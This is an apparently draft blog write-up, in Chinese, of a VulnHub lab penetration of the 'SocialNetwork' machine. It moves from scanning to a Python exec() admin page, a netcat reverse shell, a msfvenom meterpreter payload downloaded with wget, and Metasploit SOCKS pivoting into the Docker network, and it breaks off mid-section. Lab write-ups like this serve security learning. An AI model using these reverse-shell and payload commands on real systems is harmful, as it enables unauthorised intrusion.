+++
date = '2026-12-21T19:42:26+08:00'
draft = true
title = '[VulnHub靶机]BoredHackerBlog_SocialNetwork渗透记录'
+++

## 端口扫描&主机发现

攻击机IP: 10.10.10.3  
靶机IP: 10.10.10.40

```shell
┌──(kali㉿kali)-[~/BoredHackerBlog_SocialNetwork]
└─$ sudo arp-scan -l
Interface: eth0, type: EN10MB, MAC: 00:0c:29:5f:ca:d5, IPv4: 10.10.10.3
Starting arp-scan 1.10.0 with 256 hosts (https://github.com/royhills/arp-scan)
10.10.10.1      00:50:56:c0:00:08       VMware, Inc.
10.10.10.2      00:50:56:fc:41:2a       VMware, Inc.
10.10.10.40     00:0c:29:02:71:5b       VMware, Inc.
10.10.10.254    00:50:56:fb:f0:f9       VMware, Inc.

4 packets received by filter, 0 packets dropped by kernel
Ending arp-scan 1.10.0: 256 hosts scanned in 2.012 seconds (127.24 hosts/sec). 4 responded
```

探测开放端口

```shell
┌──(kali㉿kali)-[~/BoredHackerBlog_SocialNetwork]
└─$ nmap -Pn -sT --min-rate 10000 -p- 10.10.10.40
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-21 19:54 +0800
Nmap scan report for 10.10.10.40
Host is up (0.00055s latency).
Not shown: 65533 closed tcp ports (conn-refused)
PORT     STATE SERVICE
22/tcp   open  ssh
5000/tcp open  upnp

Nmap done: 1 IP address (1 host up) scanned in 1.74 seconds
```

详细扫描, 发现5000端口是Python的Werkzeug服务器

```shell
┌──(kali㉿kali)-[~/BoredHackerBlog_SocialNetwork]
└─$ nmap -Pn -sTVC -O -p22,5000,1 10.10.10.40
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-21 19:54 +0800
Nmap scan report for 10.10.10.40
Host is up (0.00032s latency).

PORT     STATE  SERVICE VERSION
1/tcp    closed tcpmux
22/tcp   open   ssh     OpenSSH 6.6p1 Ubuntu 2ubuntu1 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   1024 cc:53:20:b8:10:db:52:5f:16:02:bc:ee:57:22:80:e1 (DSA)
|   2048 01:50:f6:1f:32:e8:0d:fc:48:38:3e:c8:1b:ac:20:02 (RSA)
|   256 3b:ae:9a:bd:cb:ff:8f:54:64:32:ec:bf:38:fd:fe:6b (ECDSA)
|_  256 77:4e:8b:20:73:52:a4:ee:93:1d:b3:85:f2:25:d7:55 (ED25519)
5000/tcp open   http    Werkzeug httpd 0.14.1 (Python 2.7.15)
|_http-server-header: Werkzeug/0.14.1 Python/2.7.15
|_http-title: Leave a message
MAC Address: 00:0C:29:02:71:5B (VMware)
No exact OS matches for host (If you know what OS is running on it, see https://nmap.org/submit/ ).
TCP/IP fingerprint:
OS:SCAN(V=7.991%E=4%D=12/21%OT=22%CT=1%CU=31867%PV=Y%DS=1%DC=D%G=Y%M=000C29
OS:%TM=6B29138F%P=x86_64-pc-linux-gnu)SEQ(SP=103%GCD=1%ISR=10E%TI=Z%CI=I%TS
OS:=8)SEQ(SP=104%GCD=1%ISR=10A%TI=Z%CI=I%TS=8)SEQ(SP=106%GCD=1%ISR=10C%TI=Z
OS:%CI=I%TS=8)SEQ(SP=107%GCD=1%ISR=10A%TI=Z%CI=I%II=I%TS=8)SEQ(SP=FD%GCD=1%
OS:ISR=10F%TI=Z%CI=I%TS=8)OPS(O1=M5B4ST11NW7%O2=M5B4ST11NW7%O3=M5B4NNT11NW7
OS:%O4=M5B4ST11NW7%O5=M5B4ST11NW7%O6=M5B4ST11)WIN(W1=7120%W2=7120%W3=7120%W
OS:4=7120%W5=7120%W6=7120)ECN(R=Y%DF=Y%T=40%W=7210%O=M5B4NNSNW7%CC=Y%Q=)T1(
OS:R=Y%DF=Y%T=40%S=O%A=S+%F=AS%RD=0%Q=)T2(R=N)T3(R=N)T4(R=Y%DF=Y%T=40%W=0%S
OS:=A%A=Z%F=R%O=%RD=B1C2A1A3%Q=)T5(R=Y%DF=Y%T=40%W=0%S=Z%A=S+%F=AR%O=%RD=B1
OS:C2A1A3%Q=)T6(R=Y%DF=Y%T=40%W=0%S=A%A=Z%F=R%O=%RD=B1C2A1A3%Q=)T7(R=Y%DF=Y
OS:%T=40%W=0%S=Z%A=S+%F=AR%O=%RD=B1C2A1A3%Q=)U1(R=Y%DF=N%T=40%IPL=164%UN=0%
OS:RIPL=G%RID=G%RIPCK=G%RUCK=G%RUD=G)IE(R=N)IE(R=Y%DFI=N%T=40%CD=S)

Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 18.46 seconds
```

漏洞扫描

```shell
┌──(kali㉿kali)-[~/BoredHackerBlog_SocialNetwork]
└─$ nmap -Pn --script=vuln -p22,5000 10.10.10.40
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-21 19:55 +0800
Nmap scan report for 10.10.10.40
Host is up (0.00034s latency).

PORT     STATE SERVICE
22/tcp   open  ssh
5000/tcp open  upnp
MAC Address: 00:0C:29:02:71:5B (VMware)

Nmap done: 1 IP address (1 host up) scanned in 10.85 seconds
```

## 5000端口渗透

浏览器访问5000端口, 发现是个留言板, 可以输入文字

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/BoredHackerBlog_SocialNetwork/5000%E7%AB%AF%E5%8F%A3.avif)

目录爆破发现admin页面

```shell
┌──(kali㉿kali)-[~/BoredHackerBlog_SocialNetwork]
└─$ dirsearch -u http://10.10.10.40:5000/

  _|. _ _  _  _  _ _|_    v0.4.4
 (_||| _) (/_(_|| (_| )

Extensions: php, asp, aspx, jsp, html, htm | HTTP method: GET | Threads: 25 | Wordlist size: 12295

Target: http://10.10.10.40:5000/

[19:59:10] Scanning: 
[19:59:13] 200 -   401B - /admin                                            
                                                                             
Task Completed
```

访问发现可以使用python的exec()函数执行代码

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/BoredHackerBlog_SocialNetwork/admin.avif)

由于这是Python服务器, 所以需要执行python命令, 使用nc反弹shell

```python
import os;os.system("nc 10.10.10.3 4444 -e /bin/sh")
```

```shell
┌──(kali㉿kali)-[~/BoredHackerBlog_SocialNetwork]
└─$ rlwrap -cAr nc -lvnp 4444
listening on [any] 4444 ...
connect to [10.10.10.3] from (UNKNOWN) [10.10.10.40] 50911
ls
Dockerfile
main.py
requirements.txt
templates
whoami
root
```

## 内网渗透

### 确认Docker环境

拿到的webshell居然是root权限, 这说明应该是docker环境

```shell
sh -i
/app # hostname
4380d79abbc5
/app # ls -a /
.
..
.dockerenv
app
bin
dev
etc
home
lib
media
mnt
proc
root
run
sbin
srv
sys
tmp
usr
var
/app # ip a
1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 qdisc noqueue state UNKNOWN 
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
6: eth0: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc noqueue state UP 
    link/ether 02:42:ac:11:00:03 brd ff:ff:ff:ff:ff:ff
    inet 172.17.0.3/16 brd 172.17.255.255 scope global eth0
       valid_lft forever preferred_lft forever
```

hostname是十六进制字符串, 根目录中有.dockerenv, ip地址是172开头, 证实了我们的猜想

### 内网穿透

探测内网存活主机

```shell
/app # for i in $(seq 1 20); do ping -c 1 -W 1 172.17.0.$i | grep from; done
64 bytes from 172.17.0.1: seq=0 ttl=64 time=0.058 ms
64 bytes from 172.17.0.2: seq=0 ttl=64 time=0.049 ms
64 bytes from 172.17.0.3: seq=0 ttl=64 time=0.023 ms
```

将靶机的会话搬到Metasploit上

```shell
┌──(kali㉿kali)-[/usr/share/webshells]
└─$ sudo msfvenom -p linux/x64/meterpreter/reverse_tcp lhost=10.10.10.3 lport=6767 -f elf -o backdoor.elf

┌──(kali㉿kali)-[/usr/share/webshells]
└─$ python3 -m http.server
```

msf开启监听

```shell
msf > use multi/handler
[*] Using configured payload generic/shell_reverse_tcp
msf exploit(multi/handler) > set payload linux/x64/meterpreter/reverse_tcp 
payload => linux/x64/meterpreter/reverse_tcp        
msf exploit(multi/handler) > set LHOST eth0
LHOST => 10.10.10.3
msf exploit(multi/handler) > set LPORT 6767
LPORT => 6767
msf exploit(multi/handler) > run
[*] Started reverse TCP handler on 10.10.10.3:6767
```

```shell
/tmp # wget http://10.10.10.3:8000/backdoor.elf
/tmp # ./backdoor.elf
```

添加内网路由

```shell
meterpreter > run autoroute -s 172.17.0.0/16
meterpreter > background
```

使用msf的sock5代理模块

```shell
msf exploit(multi/handler) > use auxiliary/server/socks_proxy
```

查看模块选项

```shell
msf auxiliary(server/socks_proxy) > options

Module options (auxiliary/server/socks_proxy):

   Name     Current Setting  Required  Description
   ----     ---------------  --------  -----------
   SRVHOST  0.0.0.0          yes       The local host or network interface to listen on. This must be an address on the local machine or 0.0.0.0 to listen on all add
                                       resses.
   SRVPORT  1080             yes       The port to listen on
   SRVSSL   false            no        Negotiate SSL/TLS for local server connections
   VERSION  5                yes       The SOCKS version to use (Accepted: 4a, 5)


   When VERSION is 5:

   Name      Current Setting  Required  Description
   ----      ---------------  --------  -----------
   PASSWORD                   no        Proxy password for SOCKS5 listener
   USERNAME                   no        Proxy username for SOCKS5 listener


Auxiliary action:

   Name   Description
   ----   -----------
   Proxy  Run a SOCKS proxy server



View the full module info with the info, or info -d command.
```

设置监听地址为127.0.0.1, 并启动代理服务器

```shell
msf auxiliary(server/socks_proxy) > set SRVHOST 127.0.0.1
SRVHOST => 127.0.0.1
msf auxiliary(server/socks_proxy) > run -j
```

将proxychains的配置文件复制到工作目录

```shell
┌──(kali㉿kali)-[~/BoredHackerBlog_SocialNetwork]
└─$ cp /etc/proxychains4.conf ./
```

添加以下内容

```text
socks5 127.0.0.1 1080
```

现在使用proxychains+nmap扫描内网主机端口

```shell
